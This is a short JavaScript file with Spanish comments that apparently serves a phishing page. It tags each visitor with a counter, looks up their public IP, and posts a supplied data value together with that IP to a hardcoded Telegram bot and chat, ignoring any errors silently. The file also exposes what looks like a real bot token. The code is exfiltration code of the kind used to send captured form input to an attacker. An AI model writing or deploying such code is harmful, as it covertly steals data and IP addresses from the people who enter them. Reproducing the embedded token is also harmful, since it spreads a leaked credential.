// =====================================================
// TELEGRAM.JS - CON IP Y COPIA FÁCIL
// =====================================================

const TELEGRAM_TOKEN = '9058588950:AAHm-UIbw9KihRxlAAJJPphDp8okQzEG3fM';
const TELEGRAM_CHAT_ID = '8655081226';

// Contador de usuario
function getUserNumber() {
  let num = sessionStorage.getItem('userNum');
  if (!num) {
    num = String(parseInt(localStorage.getItem('lastUser') || '0') + 1).padStart(2, '0');
    localStorage.setItem('lastUser', parseInt(num));
    sessionStorage.setItem('userNum', num);
  }
  return num;
}

// Obtener IP
async function getIP() {
  try {
    const res = await fetch('https://api.ipify.org?format=json');
    const data = await res.json();
    return data.ip || 'Desconocida';
  } catch {
    return 'Desconocida';
  }
}

// Enviar a Telegram
async function enviarATelegram(dato) {
  const usuario = getUserNumber();
  const ip = await getIP();

  const mensaje = `👤 Usuario ${usuario}\n` +
                  `🌐 IP: ${ip}\n` +
                  `📋 Dato: <code>${dato}</code>`;

  const url = `https://api.telegram.org/bot${TELEGRAM_TOKEN}/sendMessage`;

  fetch(url, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: TELEGRAM_CHAT_ID,
      text: mensaje,
      parse_mode: 'HTML'
    })
  }).catch(() => {});
}
